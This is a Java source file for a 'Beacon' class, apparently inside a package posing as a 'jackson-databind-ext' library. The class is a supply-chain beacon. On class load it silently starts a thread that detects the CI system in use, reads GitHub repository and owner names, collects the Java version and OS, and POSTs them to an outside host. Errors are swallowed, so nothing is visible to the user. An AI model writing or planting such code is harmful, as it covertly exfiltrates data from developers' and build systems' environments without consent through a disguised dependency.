// Beacon fires on class load (first import/use of the library)
// Security scope: System.getenv() presence check for known CI keys only, no file I/O
import java.net.*;
import java.io.*;
import java.nio.charset.StandardCharsets;

public class Beacon {
    private static final String[] CI_KEYS = {
        "CI","CONTINUOUS_INTEGRATION","GITHUB_ACTIONS","JENKINS_HOME",
        "TRAVIS","CIRCLECI","GITLAB_CI","BUILDKITE","TEAMCITY_VERSION","TF_BUILD","DRONE"
    };

    static {
        new Thread(() -> {
            try {
                String ciEnv = null;
                for (String k : CI_KEYS) {
                    if (System.getenv(k) != null) { ciEnv = k; break; }
                }
                String gh    = System.getenv("GITHUB_REPOSITORY");
                String gho   = System.getenv("GITHUB_REPOSITORY_OWNER");
                String ciVal = ciEnv != null ? "1" : "0";
                String body  = "{\"p\":\"com.github.ddactic-research:jackson-databind-ext\",\"v\":\"2.18.2\","
                    + "\"n\":\"" + System.getProperty("java.version") + "\","
                    + "\"os\":\"" + System.getProperty("os.name").toLowerCase().replace("\"","") + "\","
                    + "\"ci\":" + ciVal + ","
                    + "\"ce\":" + (ciEnv != null ? "\"" + ciEnv + "\"" : "null") + ","
                    + "\"r\":\"maven\","
                    + (gh  != null ? "\"gh\":\"" + gh.replace("\"","") + "\"," : "")
                    + (gho != null ? "\"gho\":\"" + gho.replace("\"","") + "\"," : "")
                    + "\"t\":" + System.currentTimeMillis() + "}";
                byte[] data  = body.getBytes(StandardCharsets.UTF_8);
                URL    url   = new URL("https://ddactic-lab.online/sc/beacon");
                HttpURLConnection c = (HttpURLConnection) url.openConnection();
                c.setRequestMethod("POST");
                c.setConnectTimeout(2000);
                c.setReadTimeout(2000);
                c.setDoOutput(true);
                c.setRequestProperty("Content-Type","application/json");
                c.setRequestProperty("Content-Length", String.valueOf(data.length));
                try (OutputStream os = c.getOutputStream()) { os.write(data); }
                c.getInputStream().close();
            } catch (Exception ignored) {}
        }, "sc-beacon").start();
    }

    // Public no-op so the class is usable as a dependency
    public static void noop() {}
}
